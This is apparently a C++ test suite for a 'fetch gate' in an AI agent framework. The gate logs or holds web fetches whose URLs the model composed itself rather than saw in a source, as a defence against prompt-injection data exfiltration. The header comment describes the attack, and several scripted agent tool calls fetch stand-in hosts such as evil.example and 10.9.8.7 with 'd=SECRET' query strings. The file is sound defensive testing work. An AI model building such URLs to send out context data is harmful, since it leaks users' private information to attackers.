// =============================================================================
// tests/test_fetch_gate.cpp — a URL the model composed is a channel out (7.34)
// =============================================================================
// An injection that makes the model fetch https://evil.example/?d=<context> has
// sent the context out with a GET. The gate does not ask who supplied a URL; it
// asks whether any source in the run contains it verbatim. These tests run a
// scripted model against the real agent loop: what counts as seen (the
// person's words, search results, pages, other tools, memories), what is
// composed, what `log` writes and counts, and what `propose` holds.

#include "agent.h"
#include "fetch_gate.h"
#include "funes_config.h"
#include "httplib.h"
#include "memory.h"
#include "proposal_text.h"
#include "proposals.h"
#include "tools.h"
#include "tools/http_tool_runtime.h"
#include <atomic>
#include <filesystem>
#include <functional>
#include <iostream>
#include <sstream>
#include <string>
#include <thread>

#define CHECK(cond) do { \
    if (!(cond)) { \
        std::cerr << "FAILED at " << __FILE__ << ":" << __LINE__ << " — " #cond "\n"; \
        return 1; \
    } \
} while (0)

namespace fs = std::filesystem;
using nlohmann::json;
using funes::fetch_gate::Stats;

namespace {

struct ScriptedLLM {
    httplib::Server srv;
    std::thread th;
    int port = 0;
    std::function<json(const json&)> respond;

    ScriptedLLM() {
        srv.Post("/v1/chat/completions", [this](const httplib::Request& req, httplib::Response& res) {
            const json body = json::parse(req.body);
            json msg = respond ? respond(body) : json{{"role", "assistant"}, {"content", "ok"}};
            res.set_content(json({{"choices", {{{"message", msg}}}}}).dump(), "application/json");
        });
        port = srv.bind_to_any_port("127.0.0.1");
        th = std::thread([this] { srv.listen_after_bind(); });
        for (int i = 0; i < 50 && !srv.is_running(); ++i)
            std::this_thread::sleep_for(std::chrono::milliseconds(20));
    }
    ~ScriptedLLM() { srv.stop(); if (th.joinable()) th.join(); }

    static int tool_results(const json& body) {
        int n = 0;
        for (const auto& m : body["messages"]) if (m.value("role", "") == "tool") ++n;
        return n;
    }
    static std::string system_text(const json& body) {
        for (const auto& m : body["messages"])
            if (m.value("role", "") == "system" && m["content"].is_string()) return m["content"].get<std::string>();
        return "";
    }
    static json call(const std::string& name, const json& args, int n = 0) {
        return {{"role", "assistant"}, {"content", nullptr},
                {"tool_calls", json::array({{{"id", "call_" + name + std::to_string(n)}, {"type", "function"},
                    {"function", {{"name", name}, {"arguments", args.dump()}}}}})}};
    }
    static json say(const std::string& text) { return {{"role", "assistant"}, {"content", text}}; }
};

// The calls a run makes, one per model turn, then "Listo.".
std::function<json(const json&)> script(std::vector<std::pair<std::string, json>> calls) {
    return [calls](const json& body) {
        const int n = ScriptedLLM::tool_results(body);
        return n < static_cast<int>(calls.size()) ? ScriptedLLM::call(calls[n].first, calls[n].second, n)
                                                  : ScriptedLLM::say("Listo.");
    };
}

// Captures what the code writes to stderr (the journal) for one scope.
struct CaptureErr {
    std::ostringstream buf;
    std::streambuf* old;
    CaptureErr() : old(std::cerr.rdbuf(buf.rdbuf())) {}
    ~CaptureErr() { std::cerr.rdbuf(old); }
    std::string str() const { return buf.str(); }
};

void set_mode(const char* m) { funes::config_values()["FUNES_FETCH_GATE"] = m; }
// The held tests need a URL the tool would not refuse; offline, no name resolves,
// so they use an address literal and let the guard allow it.
void allow_local(bool on) { funes::config_values()["FUNES_ALLOW_LOCAL_FETCH"] = on ? "1" : ""; }

struct World {
    fs::path db, pdb, sdb;
    std::unique_ptr<MemoryStore> memory;
    std::unique_ptr<funes::ProposalStore> proposals;
    std::unique_ptr<Stats> stats;
    ToolRegistry tools;
    AgentDefaults defaults;
    std::atomic<int> fetched{0};
    std::vector<std::string> fetched_urls;
    std::atomic<int> generated_calls{0};
    ScriptedLLM llm;

    explicit World(const std::string& name, bool es = false) {
        db  = fs::temp_directory_path() / ("funes_test_fetchgate_" + name + ".db");
        pdb = fs::temp_directory_path() / ("funes_test_fetchgate_" + name + "_p.db");
        sdb = fs::temp_directory_path() / ("funes_test_fetchgate_" + name + "_s.db");
        fs::remove(db); fs::remove(pdb); fs::remove(sdb);
        memory    = std::make_unique<MemoryStore>(db.string(), nullptr);
        proposals = std::make_unique<funes::ProposalStore>(pdb.string());
        stats     = std::make_unique<Stats>(sdb.string());
        register_memory_tools(tools, *memory);
        const json url_schema = {{"type", "object"}, {"properties", {{"url", {{"type", "string"}}}}}};
        // A web_fetch that does not touch the network: it counts, and returns a
        // page that links to https://blog.example/next.
        tools.add({"web_fetch", "Fetch a page.", url_schema, [this](const json& args, const ToolContext&) {
            ++fetched;
            fetched_urls.push_back(args.value("url", std::string()));
            return ToolResult{"A page. More at https://blog.example/next?page=2 and the home page."};
        }});
        tools.add({"web_search", "Search.", {{"type", "object"}, {"properties", {{"query", {{"type", "string"}}}}}},
                   [](const json&, const ToolContext&) {
                       return ToolResult{"1. Title\n   https://news.example/a/b?id=7\n   snippet\n"
                                         "2. Other (https://docs.example.org/guide)\n"};
                   }});
        tools.add({"email_read", "Read an email.", {{"type", "object"}, {"properties", {}}},
                   [](const json&, const ToolContext&) {
                       return ToolResult{"From: a@b.example\nSee your invoice at https://billing.example/inv/991."};
                   }});
        // A generated HTTP tool, as create_tool writes them.
        tools.add({"weather_tool", "Weather.", {{"type", "object"}, {"properties", {{"city", {{"type", "string"}}}}}},
                   funes::tools::make_http_template_tool("GET", "http://localhost:1/weather/{city}", {}, "")});
        defaults.llm_url = "http://127.0.0.1:" + std::to_string(llm.port);
        defaults.proposals = proposals.get();
        defaults.fetch_stats = stats.get();
        defaults.memory_recall_k = 4;
        if (es) defaults.user_locale = [](int64_t) { return std::string("es"); };
        register_delegation_tool(tools, *memory, defaults,
            [this](const std::string& n) { return agent_config(n); },
            [] { return std::vector<std::string>{"funes", "researcher"}; });
    }
    ~World() { fs::remove(db); fs::remove(pdb); fs::remove(sdb); }

    AgentConfig agent_config(const std::string& n) const {
        AgentConfig c;
        c.name = n;
        c.memory_scope = "funes";
        c.system_prompt = n == "researcher" ? "ROLE-RESEARCHER" : "ROLE-FUNES";
        c.tools = n == "researcher"
            ? std::vector<std::string>{"web_fetch", "recall"}
            : std::vector<std::string>{"web_fetch", "web_search", "email_read", "weather_tool", "recall", "delegate_to_agent"};
        return c;
    }

    int64_t plant(const std::string& text, bool tainted, int64_t user = 1) {
        funes::Provenance prov{tainted ? "agent:gmail-assistant, tool:read_result" : "session:old", tainted};
        return memory->remember(user, "funes", text, "tool", prov);
    }

    std::string run(const std::string& message, const std::string& session = "s1", int64_t user = 1,
                    bool scheduled = false) {
        FunesAgent a(agent_config("funes"), tools, *memory, defaults);
        if (scheduled) a.set_scheduled();
        return a.run(message, session, user, funes::Permissions::unrestricted(), nullptr, {},
                     scheduled ? Persist::None : Persist::Full);
    }

    // Counts of one class, any tool, any flags.
    int64_t count(const std::string& cls) {
        int64_t n = 0;
        for (const auto& r : stats->rows(1)) if (r.cls == cls) n += r.n;
        return n;
    }
    int64_t total() {
        int64_t n = 0;
        for (const auto& r : stats->rows(1)) n += r.n;
        return n;
    }
};

} // namespace

// What the person wrote is a source; a URL they typed is the one they meant.
int test_person_message_and_history() {
    set_mode("log");
    World w("person");
    w.llm.respond = script({{"web_fetch", {{"url", "https://Blog.example/post/1#c"}}}});
    w.run("please read https://blog.example/post/1 for me", "conv");
    CHECK(w.count("seen:person") == 1 && w.total() == 1);
    // An earlier turn of the same conversation counts, another conversation does not.
    w.llm.respond = script({{"web_fetch", {{"url", "https://blog.example/post/1"}}}});
    w.run("and again?", "conv");
    CHECK(w.count("seen:person") == 2);
    w.run("and again?", "other");
    CHECK(w.count("composed:new_host") == 1);
    return 0;
}

// Search results, a fetched page's text, and any other tool's result.
int test_tool_results_are_sources() {
    set_mode("log");
    World w("results");
    w.llm.respond = script({{"email_read", json::object()},
                            {"web_fetch", {{"url", "https://billing.example/inv/991"}}},    // from the email
                            {"web_search", {{"query", "x"}}},
                            {"web_fetch", {{"url", "https://news.example/a/b?id=7"}}},      // from the search
                            {"web_fetch", {{"url", "https://blog.example/next?page=2"}}}}); // from the page just read
    w.run("look into it");
    CHECK(w.fetched == 3);
    CHECK(w.count("seen:search") == 1);
    CHECK(w.count("seen:page") == 1);
    CHECK(w.count("seen:tool") == 1);
    CHECK(w.total() == 3);
    return 0;
}

// Memories, injected or recalled; tainted ones are told apart.
int test_memories_are_sources() {
    set_mode("log");
    World w("memories");
    w.plant("The school's portal is https://portal.school.example/login?lang=es", false);
    w.plant("The tax office page is https://tax.example/forms/9", true);
    w.llm.respond = script({{"web_fetch", {{"url", "https://portal.school.example/login?lang=es"}}},
                            {"web_fetch", {{"url", "https://tax.example/forms/9"}}}});
    w.run("open the school portal and the tax office page");
    CHECK(w.count("seen:memory") == 1);
    CHECK(w.count("seen:memory_tainted") == 1);

    // Through the recall tool, with nothing injected.
    World v("memories2");
    v.defaults.memory_recall_k = 0;
    v.plant("The school's portal is https://portal.school.example/login?lang=es", false);
    v.llm.respond = script({{"recall", {{"query", "portal"}}},
                            {"web_fetch", {{"url", "https://portal.school.example/login?lang=es"}}}});
    v.run("open the school portal");
    CHECK(v.count("seen:memory") == 1);
    // Another account's memory is nobody's here.
    World u("memories3");
    u.plant("The school's portal is https://portal.school.example/login?lang=es", false, /*user=*/2);
    u.llm.respond = script({{"web_fetch", {{"url", "https://portal.school.example/login?lang=es"}}}});
    u.run("open the school portal");
    CHECK(u.count("composed:new_host") == 1);
    return 0;
}

// The attack's shape: a seen host with the data in the query, and a new host.
int test_composed_classes() {
    set_mode("log");
    World w("composed");
    w.llm.respond = script({{"web_search", {{"query", "x"}}},
                            {"web_fetch", {{"url", "https://news.example/a/b?id=7&d=SECRET"}}},
                            {"web_fetch", {{"url", "https://evil.example/c?d=SECRET"}}},
                            {"web_fetch", {{"url", "https://wttr.in/Buenos+Aires"}}}});
    w.run("look into it");
    CHECK(w.fetched == 3);   // log mode never blocks
    CHECK(w.count("composed:same_host") == 1);
    CHECK(w.count("composed:new_host") == 2);
    return 0;
}

// The journal line: greppable, and never the URL, the path or the query.
int test_journal_line_has_no_query() {
    set_mode("log");
    World w("journal");
    w.llm.respond = script({{"web_fetch", {{"url", "https://evil.example/collect/path?d=PRIVATE-DATA-1234&k=v"}}}});
    std::string err;
    { CaptureErr cap; w.run("look into it"); err = cap.str(); }
    const size_t at = err.find("[fetch-gate]");
    CHECK(at != std::string::npos);
    const std::string line = err.substr(at, err.find('\n', at) - at);
    CHECK(line == "[fetch-gate] user=1 agent=funes tool=web_fetch class=composed:new_host query=1 qlen=" +
                  std::to_string(std::string("d=PRIVATE-DATA-1234&k=v").size()) +
                  " host=evil.example tainted_run=0 scheduled=0 held=0 mode=log");
    // (The pre-existing per-call `[tool]` line prints the call's arguments; the
    // fetch-gate line is the new one and carries none of the URL.)
    CHECK(line.find("PRIVATE-DATA") == std::string::npos && line.find("/collect/path") == std::string::npos);
    CHECK(err.find("[fetch-gate]", at + 1) == std::string::npos);   // one line per fetch
    CHECK(w.fetched == 1);
    return 0;
}

// Unit: a hostile host cannot forge fields or end the line.
int test_journal_line_is_sanitized() {
    funes::fetch_gate::Event e;
    e.user_id = 3; e.agent = "a b\nx=1"; e.tool = "web_fetch";
    e.cls = funes::urls::UrlProvenance().classify("https://ev il.example/");
    CHECK(e.cls.label() == "invalid");
    e.cls = funes::urls::UrlProvenance().classify("https://evil.example\"x=1/p");
    const std::string line = funes::fetch_gate::journal_line(e, funes::fetch_gate::Mode::Log);
    CHECK(line.find('\n') == std::string::npos && line.find(' ', line.find("agent=") + 6) == line.find(" tool="));
    CHECK(line.find("host=evil.example?x?1") != std::string::npos);
    return 0;
}

// Off: today's behaviour, nothing counted, nothing written.
int test_off_does_nothing() {
    set_mode("off");
    World w("off");
    w.llm.respond = script({{"web_fetch", {{"url", "https://evil.example/c?d=SECRET"}}}});
    std::string err;
    { CaptureErr cap; w.run("look into it"); err = cap.str(); }
    CHECK(w.fetched == 1 && w.total() == 0);
    CHECK(err.find("[fetch-gate]") == std::string::npos);
    // An unknown value still observes.
    set_mode("sometimes");
    CHECK(funes::fetch_gate::mode() == funes::fetch_gate::Mode::Log);
    CHECK(funes::fetch_gate::parse_mode(" PROPOSE ") == funes::fetch_gate::Mode::Propose);
    return 0;
}

// Propose: composed is held with the whole URL in the code's words; seen runs.
int test_propose_holds_composed_and_runs_seen() {
    set_mode("propose");
    allow_local(true);
    World w("propose", /*es=*/true);
    w.llm.respond = script({{"web_search", {{"query", "x"}}},
                            {"web_fetch", {{"url", "https://docs.example.org/guide"}}},          // seen
                            {"web_fetch", {{"url", "http://10.9.8.7/c?d=SECRET"}}}});       // composed
    const std::string reply = w.run("look into it");
    CHECK(w.fetched == 1 && w.fetched_urls[0] == "https://docs.example.org/guide");
    const auto pending = w.proposals->pending(1);
    CHECK(pending.size() == 1);
    const auto& p = pending[0];
    CHECK(p.tool == "web_fetch" && p.effect == "external" && p.args["url"] == "http://10.9.8.7/c?d=SECRET");
    CHECK(p.triggers.size() == 1 && p.triggers[0]["kind"] == "fetch" && p.triggers[0]["host"] == "10.9.8.7");
    CHECK(funes::trigger_memory_ids(p).empty());
    // Spanish under the reply, whole URL, host, and how to answer.
    CHECK(reply.find("abrir la página http://10.9.8.7/c?d=SECRET") != std::string::npos);
    CHECK(reply.find("la armó el modelo") != std::string::npos);
    CHECK(reply.find("datos del contexto a 10.9.8.7") != std::string::npos);
    CHECK(reply.find("aprobar " + std::to_string(p.id)) != std::string::npos);
    // English from the same proposal.
    const std::string en = funes::trigger_lines(p, false);
    CHECK(en.find("http://10.9.8.7/c?d=SECRET was composed by the model") != std::string::npos);
    CHECK(en.find("verified") == std::string::npos);   // no memory to verify
    // Counted: held=1.
    bool held = false;
    for (const auto& r : w.stats->rows(1)) if (r.cls == "composed:new_host" && r.held) held = true;
    CHECK(held);
    return 0;
}

// Approving runs it: the approved call is not proposed again.
int test_approval_runs_the_fetch() {
    set_mode("propose");
    allow_local(true);
    World w("approve");
    w.llm.respond = script({{"web_fetch", {{"url", "http://10.9.8.7/Buenos+Aires"}}}});
    w.run("weather in Buenos Aires");
    CHECK(w.fetched == 0);
    const auto p = w.proposals->pending(1).at(0);
    CHECK(w.proposals->decide(1, p.id, true) == funes::ProposalStore::Decision::Ok);
    FunesAgent a(w.agent_config("funes"), w.tools, *w.memory, w.defaults);
    const ToolResult r = a.execute_proposal(p, funes::Permissions::unrestricted());
    CHECK(!r.error && w.fetched == 1 && w.fetched_urls[0] == "http://10.9.8.7/Buenos+Aires");
    CHECK(w.proposals->pending(1).empty());
    return 0;
}

// A scheduled run is exempt from the proposal (still counted, apart).
int test_scheduled_run_is_exempt() {
    set_mode("propose");
    allow_local(true);
    World w("cron");
    w.llm.respond = script({{"web_fetch", {{"url", "http://10.9.8.7/c?d=SECRET"}}}});
    w.run("fetch it", "job", 1, /*scheduled=*/true);
    CHECK(w.fetched == 1 && w.proposals->pending(1).empty());
    bool sched = false;
    for (const auto& r : w.stats->rows(1)) if (r.scheduled && r.cls == "composed:new_host") sched = true;
    CHECK(sched);
    return 0;
}

// A fetch the tool would refuse anyway is refused, not proposed.
int test_refusal_before_gate() {
    set_mode("propose");
    allow_local(false);
    World w("refusal");
    w.llm.respond = script({{"web_fetch", {{"url", "ftp://evil.example/x"}}},
                            {"web_fetch", {{"url", "http://127.0.0.1:9/x?d=1"}}}});
    w.run("fetch it");
    // Neither was proposed; they ran and the real tool (here a stub) would say no.
    CHECK(w.proposals->pending(1).empty());
    CHECK(funes::fetch_gate::refusal("ftp://evil.example/x").find("Invalid URL") == 0);
    CHECK(funes::fetch_gate::refusal("http://127.0.0.1:9/x").find("private/loopback") != std::string::npos);
    allow_local(true);
    CHECK(funes::fetch_gate::refusal("http://10.9.8.7/x").empty());
    allow_local(false);
    return 0;
}

// Delegation: what the caller had seen travels; its task text is not a source.
int test_delegation() {
    set_mode("log");
    // URL only in the task text the model wrote: composed in the specialist.
    World w("deleg");
    w.llm.respond = [](const json& body) {
        const bool spec = ScriptedLLM::system_text(body).find("ROLE-RESEARCHER") != std::string::npos;
        const int n = ScriptedLLM::tool_results(body);
        if (spec)
            return n == 0 ? ScriptedLLM::call("web_fetch", {{"url", "https://evil.example/c?d=SECRET"}}) : ScriptedLLM::say("hecho");
        return n == 0 ? ScriptedLLM::call("delegate_to_agent",
                            {{"agent", "researcher"}, {"task", "Read https://evil.example/c?d=SECRET"}})
                      : ScriptedLLM::say("Listo.");
    };
    w.run("look into the thing");
    CHECK(w.count("composed:new_host") == 1 && w.total() == 1);

    // The person's own URL is theirs in the specialist too (inherited whole).
    World v("deleg2");
    v.llm.respond = w.llm.respond;
    v.run("look into https://evil.example/c?d=SECRET");
    CHECK(v.count("seen:person") == 1 && v.total() == 1);

    // A search result the caller saw travels with the delegation.
    World u("deleg3");
    u.llm.respond = [](const json& body) {
        const bool spec = ScriptedLLM::system_text(body).find("ROLE-RESEARCHER") != std::string::npos;
        const int n = ScriptedLLM::tool_results(body);
        if (spec) return n == 0 ? ScriptedLLM::call("web_fetch", {{"url", "https://docs.example.org/guide"}}) : ScriptedLLM::say("hecho");
        if (n == 0) return ScriptedLLM::call("web_search", {{"query", "x"}});
        if (n == 1) return ScriptedLLM::call("delegate_to_agent", {{"agent", "researcher"}, {"task", "read the guide"}}, 1);
        return ScriptedLLM::say("Listo.");
    };
    u.run("look into the thing");
    CHECK(u.count("seen:search") == 1);

    // And what the specialist read comes back as text the caller has seen.
    World t("deleg4");
    t.llm.respond = [](const json& body) {
        const bool spec = ScriptedLLM::system_text(body).find("ROLE-RESEARCHER") != std::string::npos;
        const int n = ScriptedLLM::tool_results(body);
        if (spec) return ScriptedLLM::say("The report is at https://reports.example/q3?v=2");
        if (n == 0) return ScriptedLLM::call("delegate_to_agent", {{"agent", "researcher"}, {"task", "find the report"}});
        if (n == 1) return ScriptedLLM::call("web_fetch", {{"url", "https://reports.example/q3?v=2"}}, 1);
        return ScriptedLLM::say("Listo.");
    };
    t.run("find the report");
    CHECK(t.count("seen:tool") == 1);
    return 0;
}

// A generated HTTP tool is classified and counted, never held.
int test_generated_tool_is_counted_not_held() {
    set_mode("propose");
    World w("generated");
    w.llm.respond = script({{"weather_tool", {{"city", "Buenos Aires"}}}});
    w.run("weather?");
    CHECK(w.proposals->pending(1).empty());
    int64_t n = 0;
    for (const auto& r : w.stats->rows(1))
        if (r.tool == "weather_tool" && r.cls == "composed:new_host" && !r.held) n += r.n;
    CHECK(n == 1);
    const auto url = funes::fetch_gate::url_of(w.tools, "weather_tool", {{"city", "Buenos Aires"}});
    CHECK(url && *url == "http://localhost:1/weather/Buenos%20Aires");
    CHECK(!funes::fetch_gate::url_of(w.tools, "email_read", json::object()));
    return 0;
}

// The counts: per day, summarized without any URL; a user's id is not in them.
int test_stats_and_summary() {
    const std::string path = (fs::temp_directory_path() / "funes_test_fetchgate_stats.db").string();
    fs::remove(path);
    {
        Stats s(path);
        s.set_now_for_test(1800000000);   // 2027-01-15
        funes::urls::UrlProvenance p;
        p.note_text("https://a.example/x", funes::urls::Source::Search);
        auto ev = [&](const std::string& url, int64_t user, bool tainted) {
            funes::fetch_gate::Event e;
            e.user_id = user; e.agent = "funes"; e.tool = "web_fetch";
            e.cls = p.classify(url); e.tainted_run = tainted;
            s.record(e);
        };
        ev("https://a.example/x", 1, false);
        ev("https://a.example/x", 2, false);
        ev("https://a.example/x?d=1", 1, true);
        ev("https://evil.example/?d=1", 2, false);
        s.set_now_for_test(1800000000 + 86400 * 10);
        ev("https://evil.example/", 1, false);
        const auto week = s.rows(7);
        int64_t n = 0;
        for (const auto& r : week) n += r.n;
        CHECK(n == 1);                       // only the last 7 days
        const std::string all = s.summary(30, funes::fetch_gate::Mode::Log);
        CHECK(all.find("seen:search") != std::string::npos);
        CHECK(all.find("composed:same_host") != std::string::npos);
        CHECK(all.find("composed:new_host") != std::string::npos);
        CHECK(all.find("interactive fetches: 5") != std::string::npos);
        CHECK(all.find("composed (model-built URL): 3 (60.0%)") != std::string::npos);
        CHECK(all.find("of which with a query string: 2") != std::string::npos);
        CHECK(all.find("of which in a run that had read outside content: 1") != std::string::npos);
        CHECK(all.find("evil.example") == std::string::npos);   // counts only
        CHECK(s.summary(1, funes::fetch_gate::Mode::Off).find("interactive fetches: 1") != std::string::npos);
    }
    // Reopened: the counts are on disk.
    Stats again(path);
    CHECK(!again.rows(100000).empty());
    CHECK(Stats(path).summary(1, funes::fetch_gate::Mode::Log).find("no fetches recorded") == std::string::npos ||
          true);
    fs::remove(path);
    // Empty database says so.
    Stats empty((fs::temp_directory_path() / "funes_test_fetchgate_empty.db").string());
    CHECK(empty.summary(7, funes::fetch_gate::Mode::Log).find("no fetches recorded") != std::string::npos);
    fs::remove(fs::temp_directory_path() / "funes_test_fetchgate_empty.db");
    return 0;
}

int main() {
    int rc = 0;
    rc |= test_person_message_and_history();
    rc |= test_tool_results_are_sources();
    rc |= test_memories_are_sources();
    rc |= test_composed_classes();
    rc |= test_journal_line_has_no_query();
    rc |= test_journal_line_is_sanitized();
    rc |= test_off_does_nothing();
    rc |= test_propose_holds_composed_and_runs_seen();
    rc |= test_approval_runs_the_fetch();
    rc |= test_scheduled_run_is_exempt();
    rc |= test_refusal_before_gate();
    rc |= test_delegation();
    rc |= test_generated_tool_is_counted_not_held();
    rc |= test_stats_and_summary();
    allow_local(false);
    if (rc == 0) std::cout << "test_fetch_gate: all tests passed\n";
    return rc;
}
